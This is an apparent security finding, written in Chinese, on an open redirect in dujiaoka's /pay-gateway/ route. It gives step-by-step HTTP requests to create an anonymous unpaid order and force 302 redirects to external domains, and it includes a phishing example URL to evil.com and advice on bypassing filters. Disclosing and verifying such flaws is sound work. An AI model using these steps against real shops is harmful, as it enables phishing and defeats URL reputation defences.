# 独角数卡 dujiaoka /pay-gateway/ 开放重定向

## 一句话
`/pay-gateway/{prefix}/{method}/{orderSN}` 中 prefix 经（双重）URL 解码后直接作为 302 Location，
未做同源/白名单校验；持一个「待支付」订单号即可跳到任意外部域。

## 影响面
- 钓鱼落地：`https://<正牌商城域名>/pay-gateway/https%253A%252F%252Fevil.com%252F/x/<SN>`
  邮件/IM 里链接域名为合法商城，点开后落地攻击者站点。
- 白名单绕过：只校验域名后缀的邮件网关、短链、风控/EDR URL 信誉库会被绕过。
- 供应链/OAuth 欺骗：外站以商城域名作 Referer 起点发起跳转链。

## 前置
1. 目标为 dujiaoka（独角数卡）自动发卡站，且 /pay-gateway 路由未被反代拦截。
2. 一个「待支付」状态的有效订单号 SN（16 位大写字母数字）。
   - 匿名自建：GET /buy/<gid> 取 _token → POST /create-order（gid, by_amount=1, email, payway）
     → 302 /bill/<SN>；不需要真实支付，约 5 分钟有效，可无限续建。
3. 无需登录、无需 Cookie、无需签名、无需支付。

## 请求与回显

### 1) 取 token
```
GET /buy/43 HTTP/1.1
Host: TARGET
```
200，页面含 `<meta name="csrf-token" content="...">` 与 `name="_token"` 隐藏域。

### 2) 匿名建单
```
POST /create-order HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded

_token=<token>&gid=43&by_amount=1&email=probe@example.com&search_pwd=&payway=23
```
302 `Location: https://TARGET/bill/URGMZ6WDBZS37INN`（订单状态「待支付」）。

### 3) 正向（外部域名）
```
GET /pay-gateway/https%253A%252F%252Fexample.com%252F/x/<SN> HTTP/1.1
Host: TARGET
```
```
HTTP/2 302
location: https://example.com/
```

### 4) 正向（协议相对）
```
GET /pay-gateway/%252F%252Fexample.com/x/<SN>
```
```
HTTP/2 302
location: //example.com
```

### 5) 对照（内部前缀，行为正常）
```
GET /pay-gateway/pay%252Fepusdt/epusdt/<SN>
```
```
HTTP/2 302
location: https://TARGET/pay/epusdt/epusdt/<SN>
```

### 6) 阴性对照
```
GET /pay-gateway/https%253A%252F%252Fexample.com%252F/x/NOSUCHORDER12345
```
```
HTTP/2 200   # 「订单不存在」页面，无 Location
```
订单已过期同理 → 200，无 Location。

## 判据
- 302 的 Location 完全等于注入的外部域（或协议相对形态 `//host`）；
- 内部前缀对照能得到本站正常支付路径 → 说明 Location 由用户输入拼装；
- 无效订单号不产生 Location → 排除「该路由对任意路径都 302」的误报。

## 为什么必须双重编码
prefix 在路由层先被 Web 服务器/框架解码一次，应用再 `urldecode` 一次：
- 单重 `https%3A%2F%2Fexample.com` → 第一次解码成 `https://example.com`，第二次解码把它当普通字符串，
  但拼接后仍会被当作相对路径处理（或直接失败）→ 落到本站。
- 双重 `https%253A%252F%252Fexample.com` → 第一次解码得 `https%3A%2F%2Fexample.com`，
  第二次解码得 `https://example.com` → 成为合法外部 URL 拼进 Location。

## 边界
- `javascript:alert(1)` 这类非完整 scheme → 302 但被拼成本站路径 `https://TARGET/javascript:alert(1)/x/<SN>`，不成立。
- 需要一个真实存在的「待支付」订单号作为路径尾段，这是唯一的门槛（但门槛是零成本的匿名建单）。
- 严重度低：无直接数据外泄/接管；价值在钓鱼跳板与信誉绕过。